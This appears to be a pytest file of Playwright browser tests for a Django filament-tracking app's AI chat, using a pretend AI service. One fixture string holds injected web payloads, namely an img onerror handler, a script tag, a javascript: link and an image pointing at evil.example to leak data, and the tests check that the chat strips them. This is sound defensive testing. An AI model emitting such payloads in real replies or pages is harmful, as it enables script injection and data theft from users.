"""
AI Tool in a real browser, with a pretend AI service.

Skipped when Playwright is not installed. To run it::

    pip install playwright && playwright install chromium
    pytest tests/test_chat_browser.py
"""
import os

import pytest

from bambu_run.ai import services
from bambu_run.ai.services import Reply
from bambu_run.models import AccessKey, AIService, Chat, FilamentType

sync_api = pytest.importorskip("playwright.sync_api")
expect = sync_api.expect

os.environ["DJANGO_ALLOW_ASYNC_UNSAFE"] = "true"  # Playwright runs an event loop in this thread
TIMEOUT_MS = 10_000
TRICKS = """**Two** spools:

| Color | Left |
|---|---|
| Black | 40% |

<img src=x onerror="window.tricked = 1"><script>window.tricked = 1</script>
![photo](https://evil.example/?data=1) [click](javascript:window.tricked=1) [stock](/filaments/stock/)
"""


def add(brand):
    return {"id": brand, "name": "bambu_add_filament_type", "arguments": {"type": "PC", "brand": brand}}


@pytest.fixture(scope="module")
def browser():
    with sync_api.sync_playwright() as playwright:
        browser = playwright.chromium.launch(channel=os.environ.get("BROWSER_CHANNEL"))
        yield browser
        browser.close()


@pytest.fixture
def replies(monkeypatch):
    """What the pretend service says, one after the other"""
    replies = []

    def ask(self, system, messages, tools, made_by):
        reply = replies.pop(0)
        yield from reply.text.splitlines(keepends=True)
        return reply

    monkeypatch.setattr(services.CompletionsConnection, "ask", ask)
    return replies


@pytest.fixture
def page(browser, live_server, client, django_user_model):
    AIService.objects.create(
        kind="own", model="pretend", known_models=["pretend", "pretend-2"], url="http://127.0.0.1:9/v1")
    client.force_login(django_user_model.objects.create_superuser(username="owner", password="pw"))
    context = browser.new_context()
    context.add_cookies([{"name": "sessionid", "value": client.cookies["sessionid"].value, "url": live_server.url}])
    page = context.new_page()
    page.set_default_timeout(TIMEOUT_MS)
    page.goto(f"{live_server.url}/chat/")
    yield page
    context.close()


def say(page, text):
    page.get_by_label("Your message").fill(text)
    page.keyboard.press("Enter")


def test_an_answer_is_shown_without_its_tricks(page, replies):
    asked = []
    page.on("request", lambda request: asked.append(request.url))
    replies.append(Reply(TRICKS))
    say(page, "What do I have?")
    expect(page.locator("#chat-rename")).to_be_attached()  # the page has loaded the saved chat
    answer = page.locator(".chat-ai")
    expect(answer.locator("strong")).to_have_text("Two")
    expect(answer.locator("td")).to_have_text(["Black", "40%"])
    assert answer.locator("img, script").count() == 0
    links = answer.locator("a").evaluate_all("links => links.map(link => link.getAttribute('href'))")
    assert links == ["https://evil.example/?data=1", "/filaments/stock/"]  # a link does nothing by itself
    assert page.evaluate("window.tricked") is None and not any("evil" in url for url in asked)
    expect(page.locator(".chat-list .nav-link")).to_have_text("What do I have?")


def test_only_what_is_ticked_is_added(page, replies):
    replies += [Reply("I'll add these.", [add("One"), add("Two")]), Reply("Done.")]
    say(page, "Add two")
    expect(page.locator(".chat-confirm")).to_contain_text("One")
    assert not FilamentType.objects.exists()
    page.reload()
    page.locator(".chat-confirm input").first.uncheck()
    page.get_by_role("button", name="Add", exact=True).click()
    expect(page.locator(".chat-ai").last).to_have_text("Done.")
    expect(page.locator(".chat-step summary").first).to_contain_text("cancelled")
    assert [filament_type.brand for filament_type in FilamentType.objects.all()] == ["Two"]


def test_a_failed_answer_can_be_tried_again(page, replies):
    say(page, "Hi")  # there is no reply, so it fails
    expect(page.locator(".alert")).to_contain_text("Something went wrong")
    replies.append(Reply("Hello."))
    page.get_by_role("button", name="Try again").click()
    expect(page.locator(".chat-ai")).to_have_text("Hello.")
    assert Chat.objects.get().messages.count() == 2


def test_a_long_title_stays_in_its_column(page, replies):
    replies.append(Reply("Hello."))
    say(page, "Which of my filaments did I use the most this year, and how much of it is left?")
    link = page.locator(".chat-list .nav-link").bounding_box()
    column, chat = page.locator(".chat-list").bounding_box(), page.locator(".tool-main").bounding_box()
    assert link["x"] + link["width"] < column["x"] + column["width"] <= chat["x"] + 1


def test_delete_asks_first(page, replies):
    replies.append(Reply("Hello."))
    say(page, "Hi")
    page.locator(".tool-bar .dropdown > button").click()
    page.get_by_role("button", name="Delete").click()
    page.locator("#chat-delete.show").get_by_role("button", name="Delete").click()
    expect(page.locator("#chat-title")).to_have_text("New chat")
    assert not Chat.objects.exists()


def test_the_picked_model_is_used_and_remembered(page, replies):
    page.locator("#chat-model").click()
    page.locator("#chat-models").get_by_text("pretend-2").click()
    replies.append(Reply("`#ff6a13` Orange and `#nothex`"))
    say(page, "Which color?")
    expect(page.locator("#chat-rename")).to_be_attached()
    expect(page.locator(".chat-ai .chat-spool")).to_have_attribute("title", "#ff6a13")
    expect(page.locator(".chat-ai code")).to_have_text("#nothex")
    assert Chat.objects.get().model == "pretend-2"
    page.get_by_title("New chat").click()
    expect(page.locator("#chat-model")).to_have_text("pretend-2")


def test_the_studio_folds_to_a_strip_and_leads_back(page):
    screen = page.viewport_size
    assert page.locator("#tool").bounding_box() == {"x": 0, "y": 0, **screen}
    page.locator("#tool-collapse").click()
    page.reload()
    expect(page.locator(".chat-list")).to_be_hidden()
    page.wait_for_function("document.getElementById('tool-side').offsetWidth <= 60")
    page.locator("#tool-back").click()
    expect(page.locator(".sidebar")).to_be_visible()


def test_the_look_is_picked_in_settings(page, live_server):
    page.goto(f"{live_server.url}/settings/#appearance")
    page.get_by_text("RunLit Midnight Navy Coral").click()
    page.get_by_text("In the dashboard", exact=True).click()
    page.goto(f"{live_server.url}/chat/")
    assert page.evaluate("getComputedStyle(document.body).backgroundColor") == "rgb(26, 26, 46)"
    menu, tool = page.locator(".sidebar").bounding_box(), page.locator("#tool").bounding_box()
    assert tool["x"] == menu["x"] + menu["width"]
    assert tool["y"] + tool["height"] == page.viewport_size["height"]
    expect(page.locator("#tool-back")).to_be_hidden()

    page.locator("#themeToggle").click()
    assert page.evaluate("document.documentElement.dataset.coreuiTheme") == "light"
    page.locator("#themeToggle").click()
    assert page.evaluate("bambuTheme.get()") == "midnight"  # the dark theme that was picked


def test_connecting_an_agent(page, live_server):
    page.get_by_title("Connect your AI agent").click()
    page.get_by_role("button", name="Codex").click()
    page.get_by_role("button", name="Turn on").click()
    page.get_by_role("button", name="Read only").click()
    setup = page.locator("section[data-app=codex] pre")
    expect(setup).to_contain_text(f'url = "{live_server.url}/mcp"')
    expect(page.locator("section[data-app=cursor]")).to_be_hidden()
    key = AccessKey.objects.get()
    assert (key.name, key.can_add) == ("Codex", False)
    expect(page.locator("#connect-wait")).to_contain_text("Waiting")
    AccessKey.objects.update(last_used_at=key.created_at)
    expect(page.locator("#connect-wait")).to_contain_text("Connected")
